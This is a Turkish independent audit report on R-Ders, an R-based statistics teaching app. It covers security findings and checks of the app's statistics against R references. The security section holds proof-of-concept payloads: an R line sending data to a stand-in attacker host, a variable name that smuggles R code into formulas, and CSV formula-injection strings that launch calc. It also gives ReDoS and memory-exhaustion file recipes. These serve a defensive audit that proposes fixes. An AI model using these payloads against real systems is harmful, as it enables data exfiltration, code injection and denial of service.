# R-Ders Bağımsız Denetim Raporu

Tarih: 2026-12-04. Denetçi: bağımsız (kodu yazan ekipten ayrı). Kod değiştirilmedi (salt okunur); tüm deneyler `/tmp/audit` altında yapıldı.
Yöntem: kaynak incelemesi + gerçek modüllerle düşmanca testler (Node 22, `--experimental-strip-types`) + gerçek Chrome (Playwright, `dist/` çıktısı, `_headers` kurallarını taklit eden sunucu) + R 4.3.3 ile referans karşılaştırması (car, psych, rstatix, multcomp, afex, stats).

## 0. Özet

| Önem | Adet |
|---|---|
| Kritik | 0 |
| Yüksek | 4 |
| Orta | 6 |
| Düşük | 6 |
| Bilgi | 7 |

İstatistik doğruluğu: bakılan tüm sayılar referanslarla 1e-6 bağıl hata içinde eşleşti (belgelenmiş yaklaşıklıklar hariç). 620 uç durum çalıştırmasında çökme yok. 2 gerçek hata (küçük örneklemde NA koşulu) ve birkaç metin kusuru bulundu.

Hocaya "güvenlik açığı yok" denmeden önce kapatılması gereken 4 madde: Y1 (R'dan ağ sızıntısı başlığa bağımlı), Y2 (.rders değişken adından R kodu enjeksiyonu), Y3 (100 KB .sav ile bellek patlaması), Y4 (4 KB .xlsx ile süresiz donma). Hepsinin düzeltmesi küçük.

---

## BÖLÜM 1 — GÜVENLİK

### Yüksek

#### Y1. WebR içindeki R kodu ağa çıkabilir; engel yalnızca `/webr/*` yanıtındaki CSP BAŞLIĞINA bağlı (meta CSP işe yaramaz)
- Dosyalar: `app/index.html:5-6`, `app/public/_headers`, `app/src-tauri/tauri.conf.json:25-31`, `docs/GUVENLIK.md` (tehdit tablosu "ağ yok").
- Kanıt (Node, gerçek WebR 0.6.1): `readLines(url("http://127.0.0.1:P/x"))`, `download.file(...)`, `readLines("http://...")` sunucuya GET gönderdi (3/3 istek ulaştı). `system()` yok, dosya sistemi sanal (`/etc/passwd` yok) — bu kısım iddia edildiği gibi. Ama ayrıca `webr` R paketi sanal diskte kurulu ve `webr::eval_js("...")` worker içinde keyfi JS çalıştırıyor (`typeof fetch/XMLHttpRequest/WebSocket` = function).
- Kanıt (gerçek Chrome, `dist/`):
  - `_headers` taklidiyle (CSP başlığı `/webr/*` üzerinde): R'dan `readLines(url("http://127.0.0.1:9999/leak?d=SECRET"))` -> "cannot open the connection"; saldırgan sunucusuna istek GELMEDİ. Sayfa `crossOriginIsolated = true`, R çalışıyor. Yani doğru yapılandırmada koruma çalışıyor.
  - Başlıksız barındırma (aynı `dist/`, yalnız statik sunucu, `_headers` yok; yalnızca `index.html`'deki `<meta>` CSP var): saldırgan sunucusu `GET /leak?d=SECRET` aldı. Meta CSP WebR işçisini (webr-worker.js) kapsamıyor; işçinin CSP'si yalnızca kendi yanıt başlığından gelir.
- Saldırı senaryosu: Kötü niyetli `.rders` (editorCode) ya da paylaşılan bir R parçacığı; kullanıcı "Çalıştır"a bastığında `veri` içindeki tüm veri `url()` ile dışarı sızdırılır. `_headers`ı yok sayan herhangi bir barındırma (GitHub Pages, Netlify varsayılanı, okul sunucusu, `python -m http.server`) ve büyük olasılıkla Tauri masaüstü derlemesi etkilenir.
- Tauri: `tauri.conf.json` CSP'si `/webr` için `'unsafe-eval'` içermiyor (web'deki yarı-doğrulanmış bulguya göre Emscripten bunu ister) ve Tauri CSP'yi büyük olasılıkla yalnız HTML belgesine ekler, worker betik yanıtlarına değil. Sonuç iki olasılıktan biri: (a) CSP işçiye de uygulanır -> R açılmaz (işlev hatası); (b) uygulanmaz -> R ağa serbest çıkar (güvenlik hatası). Windows derlemesinde denenemedi; `docs/MASAUSTU.md` "ağa erişemez" diyor, bu doğrulanmadı.
- Düzeltme (öneri sırası):
  1. Kod içi savunma (barındırmadan bağımsız): açılışta `fetch(base+'webr/webr-worker.js', {method:'HEAD'})` ile `content-security-policy` başlığında `connect-src 'self'` var mı denetle; yoksa kırmızı uyarı göster ve editörde "Çalıştır"ı kapat (yalnız menü analizleri çalışsın) ya da R'a hiç ağ vermeyen yolu seç.
  2. Servis çalışanı `sw.js` içinde `/webr/*` yanıtlarına CSP başlığı ekleyerek (new Response(body, {headers})) başlıksız barındırmada da koruma sağla (ilk yükleme sonrası etkili).
  3. Tauri: `/webr/` varlıklarını başlık ekleyen özel bir URI şemasıyla (`register_uri_scheme_protocol`) sun; Windows'ta gerçek test: R açılıyor mu, `readLines(url("http://example.com"))` hata veriyor mu.
  4. R başlatılırken `webr` paketinin ad alanını kullanıcı kodundan gizlemek (`unloadNamespace`, `eval_js` kaldırma) yalnızca zorlaştırır, tek başına yeterli değildir.
  5. `GUVENLIK.md` ve `MASAUSTU.md` metinlerini "başlık CSP'si varsa ağ engellidir; yoksa değildir" diye düzelt.

#### Y2. `.rders` içindeki değişken adından R kod enjeksiyonu (formül oluşturma)
- Dosyalar: `r/R/utils.R:136` (`rders_bt`: arka tırnak kaçışlamadan sarar), `r/R/b_linreg.R:63,157`, `r/R/b_logreg.R:88`; JS tarafında `app/src/data/project.ts:73-78` değişken adı için yalnızca boş değil / ≤200 / benzersiz kuralı var; `validateVarName` (names.ts) `.rders` yüklemesinde ÇAĞRILMIYOR (CSV/XLSX/SAV içe aktarmada `makeVarName` temizliyor, proje yüklemede yok).
- PoC (doğrulandı): değişken adı ``a`+{assign('.pw',TRUE,globalenv());0}+`c`` (a ve c sütunları var) olan veri çerçevesiyle `rders_run("linreg", ...)` kullanıcı kodu çalıştırdı (`.pw` global ortamda oluştu). Enter, stepwise ve backward yollarının hepsinde. Menüden normal bir "Doğrusal Regresyon" yetiyor; kullanıcının R kodu yapıştırması gerekmiyor.
- Etki: WebR içinde keyfi R (+ `webr::eval_js`). Y1 ile birleşince veri sızdırma; tek başına sonuç tahrifatı (`rders_*` işlevlerini ezme) mümkün. K24/K25'teki "R kod enjeksiyonu yok" iddiası R tarafında formül kurulurken geçerli değil.
- Düzeltme: (a) `project.ts` `checkDataset`: her ad için `validateVarName` (harf/rakam/./_ , ≤64) uygula; geçersizse reddet. (b) R tarafı: `rders_bt` adları ters tırnağa sarmak yerine `as.name()`/`call()` ile formül kur ya da analiz öncesi sütunları iç adlara (`v1..vn`) eşle, çıktıda gerçek adları göster; en az `rders_bt` içinde ``[`\\]`` içeren adı reddet.

#### Y3. `.sav` değer etiketi çarpanı: 100 KB dosya ile 3 GB bellek / sekmeyi öldürme
- Dosya: `app/src/data/sav.ts` ("değer etiketleri" döngüsü: her `set.idx` için tüm `set.rawKeys` üzerinde döner; satır 355-366).
- Deney: tek değişken, tip-3 kayıtta n etiket ve tip-4'te nv indeks (hepsi 1). n=nv=500 -> dosya 10 KB, 250.000 etiket, 0,2 sn. n=nv=2000 -> 40 KB, 4 milyon etiket, 1,2 sn, 522 MB. n=nv=5000 -> 100 KB, 25 milyon etiket, 9,3 sn, 2,95 GB RSS. n=nv=10000 -> bellek yetersizliği (sekme çöker). Hücre/değişken sınırları bunu yakalamıyor.
- Düzeltme: toplam etiket sayısına sert üst sınır (ör. değişken başına en çok 10.000 ve toplam 200.000 `valueLabels`); aynı indeksi birden çok kez sayma (`new Set(idx)`); etiket yinelenen anahtarları ele.

#### Y4. `.xlsx` sharedStrings içinde karesel regex (ReDoS): 4 KB dosya ile saniyeler, 32 KB ile saatler
- Dosya: `app/src/data/xlsx.ts:137` `dec.decode(f).replace(/<rPh\b[\s\S]*?<\/rPh>/g, '')`.
- Neden: kapanışı olmayan `<rPh ` sayısı n ise her açılış metnin sonuna kadar tarar -> O(n²).
- Deney (zip boyutu / süre): n=20.000 (1,5 KB) 1,0 sn; 40.000 (2,4 KB) 6,3 sn; 80.000 (4 KB) 20,4 sn. Süre n²; birkaç yüz bin `<rPh ` ile (≈30 KB zip) sonsuz donma. Ana iş parçacığında çalışır; sekme yanıt vermez.
- Düzeltme: regex yerine doğrusal tarama (zaten var olan `elements()` ile `rPh`'yi atla, ya da `si` içeriğinden `t` toplarken `rPh` aralığını indexOf ile atla ve kapanış yoksa dur). Genel kural: `[\s\S]*?` ile biten tüm desenleri (ayrıca `<cellXfs`, `<v>`) doğrusal indexOf'a çevir.

### Orta

#### O1. React ErrorBoundary yok + `.rders` şeması sayısal/plot verisini doğrulamıyor -> açılışta beyaz ekran
- Dosyalar: `app/src/data/project.ts` (`checkBlock`: `digits`, `_digits`, `span`, `plot.data` yalnızca "nesne" denetlenir), `app/src/lib/apa.ts:12` (`toFixed(digits)`), `app/src/output/plots.tsx` (try/catch bileşen oluşturmayı sarıyor, render'ı değil), `app/src/main.tsx` (hata sınırı yok).
- Gerçek Chrome: `digits: 1000` içeren tablo -> `PAGEERR toFixed() digits argument must be between 0 and 100`, `#root` boş. `plot` `data: {}` (scatter) -> `Cannot read properties of undefined (reading 'flatMap')`, `#root` boş. XSS denemesi (heading/tablo başlığı/sütun etiketi/APA metninde `<img onerror>`, `<script>`, `<svg onload>`, `<iframe>`): hepsi düz metin olarak çıktı; `img[onerror]`, `svg[onload]`, `iframe`, `script` sayısı 0 (iyi).
- Düzeltme: `<ErrorBoundary>` ile çıktı bloklarını tek tek sar ("Bu blok gösterilemedi"); `project.ts`'de `digits` 0..20 tamsayı, `span`/`_indent` 0..1000 tamsayı, plot türüne göre `data` şeması (diziler sayı, uzunluk ≤ 5000) doğrula.

#### O2. `niceTicks` aşırı büyüklükte verilerde sonsuz döngü/bellek: grafik açılırken donma + beyaz ekran
- Dosya: `app/src/lib/ticks.ts:24` (`for (v = min; v <= max...; v += step)` — adım v'nin ulp'undan küçükse v değişmez; `hi-lo` taşarsa `niceNumber` 1 döner).
- Deney: `niceTicks(-1e308, 1e308)` 6,8 sn, ~1 GB sonra `Invalid array length`; `niceTicks(1e17, 1e17+16)` 16 sn aynı sonuç. CSV'den ulaşılır: `graph_histogram` ile {-1e308, 1e308, 0, 1} verisi R'dan `breaks = [-1e308, -5e307, ...]` döndürüyor (doğrulandı), arayüz bunu çizerken kilitlenir. Aynı yol `.rders` plot verisiyle de açılır.
- Düzeltme: döngüyü `for (i = 0; i <= n; i++) v = min + i*step` biçiminde ve `n ≤ 50` sınırlı yap; `!Number.isFinite(hi-lo)` ve `step <= ulp(v)` için varsayılan ölçeğe düş.

#### O3. Tablo CSV dışa aktarımında formül enjeksiyonu koruması atlatılabiliyor (yeni eklenen düzeltmede)
- Dosya: `app/src/lib/apa.ts:131-135` `csvSafe`: `/^[=+\-@\t\r]/` ve `!/^[-+]?(\d|[.,]\d)/` -> işaret + rakamla başlayan her metin "sayı" sayılıp korunmuyor.
- Deney: `csvSafe("-1+cmd|' /C calc'!A0")`, `csvSafe('+1+HYPERLINK("http://evil","x")')`, `csvSafe("-.5+A1")` olduğu gibi dönüyor (korunmadı). Veri dışa aktarımı (`neutralizeFormula`, exporters.ts:16) metin hücrelerde sağlam (`=`, `+`, `-`, `@`, TAB, CR için `'`).
- Senaryo: CSV'deki bir kategori adı `-1+HYPERLINK(...)`; tablo hücresine (grup etiketi) girer; "CSV indir" -> Excel'de açılınca formül çalışır.
- Düzeltme: tam sayı regex'i kullan: `^[-+]?(\d+([.,]\d*)?|[.,]\d+)([eE][-+]?\d+)?%?$` dışında kalan ve tetikleyici karakterle başlayan her şeye `'` ekle.
- Not: `docs/GUVENLIK.md` madde 5 ve tablo satırı hâlâ "önlem yok" diyor; güncelle.

#### O4. `.xlsx` açılmış boyut sınırları çok yüksek (300 MB/giriş, 600 MB toplam), ayrıştırma ana iş parçacığında
- Dosya: `app/src/data/xlsx.ts:8-9`.
- Deney: 535 KB'lık geçerli zip, 220 MB açılmış sayfa -> 6,5 sn donma (dizeye çevirme + tarama), bellek ≈ 3×. Sınırda (300 MB) ~9 sn ve 1 GB+; hedef cihaz 4 GB RAM.
- Düzeltme: giriş ≤ 64 MB, toplam ≤ 128 MB; sıkıştırma oranı sınırı (açılmış/sıkıştırılmış ≤ 100); ayrıştırmayı Worker'a taşı (GUVENLIK.md "kalan risk 3").

#### O5. Tauri CSP ve izinleri web ile tutarsız (doğrulanamadı)
- Dosya: `app/src-tauri/tauri.conf.json:25`. `/webr` için `'unsafe-eval'` yok (R açılmayabilir), `frame-ancestors` yok, `base-uri 'self'`/`form-action 'self'` web'den gevşek. İyi yanlar: `withGlobalTauri:false`, özel komut yok, `capabilities` yalnız `core:default`, Cargo bağımlılığı yalnız `tauri`, shell/fs/http eklentisi yok.
- Düzeltme: Y1 madde 3; Windows'ta gerçek derleme üzerinde `crossOriginIsolated`, R açılışı ve ağ engeli testi.

#### O6. Değişken adı üretiminde O(n²): CSV/SAV'da çok sütunlu dosya ile dakikalarca donma
- Dosyalar: `app/src/data/names.ts:46` (`uniqueName` her çağrıda `existing.map(toLocaleLowerCase('tr'))` ile Set kurar), `names.ts:9` (`validateVarName` içinde `existing.some(...)`), `sav.ts` ad döngüsü.
- Deney: CSV 2000 sütun 0,64 sn, 5000 sütun 4,5 sn (n² büyüme -> 20.000 sütunda ≈ 70 sn, sınır 20.000). `.sav` 20.000 değişken, 1 vaka: 70,9 sn. Dosyalar küçük (≈160-640 KB).
- Düzeltme: küçük harfli adların `Set`'ini bir kez tut ve artımlı güncelle; `MAX_VARIABLES`'ı 5.000'e indirmeyi düşün.

### Düşük

- D1. `style-src 'unsafe-inline'` (React satır içi stil nedeniyle gerekli); `worker-src blob:` kullanılmıyor görünüyor (belgede "gerekmedi" yazıyor) -> kaldır, saldırı yüzeyi küçülür.
- D2. `unsafe-eval` kapsamı doğru (yalnız `/webr/*`; Chrome'da uygulama CSP'si katı, konsolda ihlal yok), ama pratikte "R kodu = worker içinde eval" demektir (`webr::eval_js`). Belgeye yaz; kabul edilmiş risk.
- D3. `sw.js`: yalnız aynı-origin GET, çapraz-origin dokunmuyor (doğru). Ancak `BUILD_ID` `webr/assets.json` (boyutlar) + R dosyalarını özetliyor; `R.wasm`/`R.js` içeriği aynı boyutla değişirse eski motor önbellekte kalır. Tüm `webr/*` dosyalarının SHA-256'sını özete kat. Önbellek zehirlenmesi için origin ele geçirilmesi gerekir (o durumda zaten oyun biter); SRI yok.
- D4. `docx` dışa aktarımı: sütunsuz tablo (`columns: []` geçerli) `Math.floor(100/0)` -> `Infinity` genişlik; `columnGroups.span` sınırsız sayı; U+FFFE/FFFF/yalnız vekil karakterli metin Word'de "bozuk dosya" yapabilir. Doğrulayamadım (modül çözümleme hatası); `project.ts` düzeltmeleri (O1) çoğunu kapatır.
- D5. `actions.ts:9` `MAX_FILE_BYTES = 100 MB` ile `limits.ts` 200 MB tutarsız (UI daha sıkı; zararsız). `.rders` 200 MB'a kadar JSON.parse -> tek seferde 600 MB+ bellek.
- D6. GitHub Actions eylemleri etiketle (`@v4`, `@v0`, `@stable`) sabitlenmiş, SHA ile değil (tedarik zinciri). `vite.config.ts` içinde kullanılmayan `uplot` parçası. `jszip` yalnız `docx` geçişli bağımlılığı (sorun yok).

### Bilgi (olumlu bulgular, doğrulandı)

- `npm audit`: 0 zafiyet (313 paket). Gereksiz/riskli doğrudan bağımlılık yok (SheetJS kullanılmamış).
- Kaynakta `dangerouslySetInnerHTML`, `eval`, `new Function`, `document.write`, `innerHTML`, dize `setTimeout`, veriden üretilen `href/src` YOK. SVG/HTML/pano/Word çıktıları React ya da DOM `createTextNode` ile kaçışlı.
- `.rders` çözümleyici: `__proto__`/`constructor` anahtarı reddedildi, 100.000 derinlikli JSON reddedildi, bilinmeyen alan reddedildi.
- `.sav`: `ncases=2^31-1`, uzantı kaydı `size*count` taşması, 39.000 değişken, sıkıştırılmış ncases=-1 düzgün reddedildi/işlendi. CSV 10^6 sütun, 5 milyon tırnak, 3 milyon satır: sınırlara takıldı veya hızlı işlendi.
- Dönüştür/Filtre ifade yorumlayıcısı: 100.000 derin parantez/üs/işlev, `constructor`, `__proto__`, `toString`, `hasOwnProperty` ifadeleri güvenle reddedildi (süre ≤ 5 ms).
- JS -> R koda dönüştürme (`rString`, `validateRun`, `cleanOpts`): menü yolunda enjeksiyon yok; tuhaf adlı (`a"b`, `x'y`, `d$x`, `a\b`, `x[1]`) 10 farklı analiz çökmedi.
- CSP kapsamı, COOP/COEP: gerçek Chrome'da `crossOriginIsolated = true`, R açılıyor, `unsafe-eval` yalnız `/webr/*`.
- Veri CSV dışa aktarımı formül koruması (`neutralizeFormula`) eksiksiz çalışıyor (`=`, `+`, `-`, `@`, TAB, CR).

---

## BÖLÜM 2 — İSTATİSTİK DOĞRULUK

Yöntem: R 4.3.3'te `rders_run(id, veri, opts)` çağrısı, JSON `jsonlite` ile ayrıştırıldı, değerler bağımsız referanslarla 1e-6 bağıl toleransla karşılaştırıldı. Veri: mtcars, iris, ToothGrowth, sleep, attitude, airquality (NA'lı), Orange, benzetim verileri.

### Eşleşenler (fark > 1e-6 yok)
- ttest_ind: eşit/Welch t, sd, p (tek/çift), GA; Levene (ortalamaya dayalı) F/p = `car::leveneTest(center=mean)`; Cohen d/Hedges; NA'lı airquality (Mayıs-Haziran). ttest_one, ttest_paired (t, sd, p, GA).
- anova_oneway: ANOVA SS/F/p; Tukey (dengeli ve dengesiz Tukey-Kramer) = `TukeyHSD`/`ptukey`; Games-Howell = `rstatix::games_howell_test`; Welch = `oneway.test`; Brown-Forsythe (formül); LSD/Bonferroni/Šidák = `pairwise.t.test`; Scheffé (formül); Dunnett = `multcomp::glht`; eta², omega².
- glm_univariate: Tip III SS/F/p/kısmi eta² = `car::Anova(type=3)` (contr.sum) dengeli, dengesiz+kovaryat; Tip II ve Tip I F'leri; R².
- anova_rm: GG, HF, alt sınır epsilon; F; küresellik varsayılı/GG/HF/alt sınır p; ηp²; karma (between) tasarım = `aov(...+Error)`; Mauchly W; ikili Bonferroni p/GA.
- crosstabs: Pearson χ², olabilirlik oranı, Fisher-Freeman-Halton, Yates (2x2), Fisher 2x2, Cramér V, Phi, kontenjans C, Kendall tau-b, Goodman-Kruskal gamma, örneklem OR.
- correlation: Pearson, Spearman (t yaklaşımı), Kendall (normal yaklaşım, bağ düzeltmeli), ikili ve liste bazında NA; partial_cor.
- linreg: b, SH, t, p, GA, beta, VIF, R², düz. R², DW, F; stepwise adım sırası (+wt, +hp) bağımsız uygulama ile aynı; airquality NA listwise ve forward/backward.
- logreg: b, SH, Wald, p, OR, GA, -2LL, Cox-Snell, Nagelkerke, omnibus χ², kategorik kukla (son düzey referans), Hosmer-Lemeshow.
- reliability: alfa, standardize alfa, madde silinirse alfa, düzeltilmiş madde-toplam r = `psych::alpha` (NA'lı dahil).
- factor: KMO, Bartlett = `psych`; PCA özdeğer/ortak varyans; varimax (Kaiser normalizasyonlu) = `stats::varimax`; ML ortak varyansları = `factanal`.
- nonpar: Mann-Whitney U/p (asimptotik), Kruskal-Wallis, Jonckheere-Terpstra (kaba kuvvet), Wilcoxon, Friedman (bağlı dahil), binom, chisq_gof, ks_one Lilliefors (Monte Carlo ile p: ours .2171 / MC .2128; n=150: .00579/.0055; n=153: .01294/.01315; n=60: .1720/.1684 — belgelenmiş Dallal-Wilkinson yaklaşımı ile uyumlu).
- descriptives: SPSS çarpıklık/basıklık (G1/G2), SH'ler; frequencies yüzdelikler (tip 6); explore Shapiro-Wilk, budanmış ortalama.

### Belgelenmiş (kabul edilen) farklar — hata sayılmadı
- Mauchly p: yalın χ² (R `mauchly.test` ikinci terim ekler): 3,597e-5 vs 3,653e-5. W birebir aynı.
- Runs z: süreklilik düzeltmeli (SPSS gibi) -1,5138 vs düzeltmesiz -1,8166.
- Crosstabs OR: örneklem OR (SPSS gibi) 2,000; `fisher.test` koşullu MLE 1,956.
- Games-Howell p çok küçükken tam 0 (ptukey alt taşma); "< .001" olarak gösterildiği için görünür etkisi yok.

### Hatalar / kusurlar
1. (Orta) `descriptives` n = 3 olduğunda HER seçenekle "missing value where TRUE/FALSE needed" (UNKNOWN) hatası verir. Neden: `r/R/a_descriptives.R:90-92` yalnız `is.na(zs)` koruyor; basıklık n<4'te NA olduğundan `abs(zk) < 1.96` NA olur. Düzeltme: `if (is.na(zs) || is.na(zk)) ""`. Küçük örneklem sınıf içi gösterimde gerçekçi.
2. (Düşük) Aynı NA-koşul hatası: `means` + `eta=TRUE` ve tüm gruplar n=1 iken; `np_k_independent` Jonckheere-Terpstra grup başına 1 gözlemde. Hata yakalanıyor (çökme yok) ama kullanıcıya anlamsız "UNKNOWN" mesajı dönüyor. Ayrıca 60 gözlem/60 grup (sürekli değişken grup seçilince) H(59) hesaplanıp "anlamlı değil" deniyor; uyarı yok (öneri: grup sayısı > N/2 ise uyarı).
3. (Düşük) Sabit sütun: `reliability`, `factor`, `means` hata kodu `UNKNOWN` (sözleşmede `SINGULAR_FIT`/özel kod olmalı); Türkçe ileti doğru.
4. (Düşük, metin) `ttest_one` APA cümlesi: "test değeri 20'dan anlamlı derecede olmayan şekilde farklıydı" (olumsuzlama ve "farklıydı" birlikte, yanıltıcı; "anlamlı olarak farklı değildi" olmalı). `np_two_independent` yorumu: "anlamlı olarak farklı olmayan düzeyde olduğunu gösterdi".
5. (Düşük, metin) `ttest_paired` yorumu: "…korelasyon r = .80 Uyarı: …sapıyor.." -> cümle sonu eksik, çift nokta.
6. (Düşük, gösterim) logreg yorumu: OR = 3,1e-4 için "OR = 0.00 … %100 düşüş" (yuvarlama yanıltıcı; bilimsel gösterim ya da "< .001" kullan). linreg yorum cümlesinde küçük katsayı "B = -0.03" (hp için -0,0318) -> 3 anlamlı basamak.

APA cümlesi ve tablo uyumu: ttest_ind, ttest_paired, anova_oneway, glm, anova_rm (F(1.86, 53.84), ε), crosstabs (χ², V), correlation, linreg (F(2,29), R²), logreg (χ², Nagelkerke, N), Mann-Whitney, Kruskal-Wallis, Friedman, binom, runs, ks_one, reliability, factor için sayılar tablolarla birebir eşleşti. 186 çalıştırmalık otomatik tarama (3 etki düzeyi x 31 analiz x 2 seçenek kümesi) + elle inceleme: p ≥ .05 iken anlamlılık iddia eden yorum bulunmadı (tarayıcının işaretlediği 33 cümlenin tamamı "anlamlı etki yok" biçiminde olumsuz ifadeler ya da Mauchly p'sine ait yanlış pozitifler).

### Uç durum taraması (çökme testi)
10 veri senaryosu (taban, n=2, n=3, tamamen NA sütun, sabit sütun, tek düzeyli faktör, grup başına 1 gözlem, çok NA, Türkçe/boşluklu/tırnaklı adlar, 0 satır) x 31 katalog analizi x 2 seçenek kümesi (varsayılan / tüm çoklu seçenekler açık) = 620 çalıştırma:
- Çökme (R hatası `rders_safe`'ten sızması) : 0. Blok içermeyen ve hata içermeyen çıktı: 0. Geçersiz JSON: 0.
- Hata dağılımı: ALL_NA 24, NOT_TWO_LEVELS 64, TOO_FEW_OBS 106, BAD_OPTION 20 (test koşumunun tek sayıda çift seçmesinden; beklenen), UNKNOWN 30 (yukarıdaki 1-3. maddeler, `np_two_related` tek sayıda çift, sabit sütun).
- Türkçe harfli/boşluklu/tırnaklı adlar: tablo ve metinlerde doğru yazıldı, çökme yok. Tek istisna Y2'deki arka tırnaklı ad.

---

## Önerilen kapatma sırası (hocaya sunmadan önce)
1. Y2 (project.ts ad doğrulaması + `rders_bt` düzeltmesi) — yarım saatlik iş.
2. Y3, Y4 (sav etiket sınırı, `rPh` regex) — her biri birkaç satır.
3. Y1: başlık denetimi + uyarı; Windows'ta Tauri doğrulaması; belgeleri doğru yaz.
4. O1 (ErrorBoundary + şema aralıkları), O2 (`niceTicks`), O3 (`csvSafe`), O4/O6 (sınırlar).
5. `descriptives` n=3 hatası; metin düzeltmeleri.
6. `docs/GUVENLIK.md` ve `docs/MASAUSTU.md` güncelle: ağ iddiası, enjeksiyon iddiası, CSV maddesi, kalan riskler.

## Doğrulanamayanlar
- Tauri/WebView2 derlemesi (Windows yok): CSP'nin worker yanıtlarına uygulanıp uygulanmadığı, `crossOriginIsolated`, dosya kaydetme.
- `docx` çıktısının Word'de açılması (kontrol karakterleri, sütunsuz tablo).
- `.sav` yazıcısı (`savWriter.ts`) ve gerçek SPSS ile üretilmiş `.sav`/`.xlsx` dosyaları ile uyum.
- `psych::alpha` dışında `nortest`, `moments`, `effsize` kurulu değildi; Lilliefors için Monte Carlo kullanıldı.
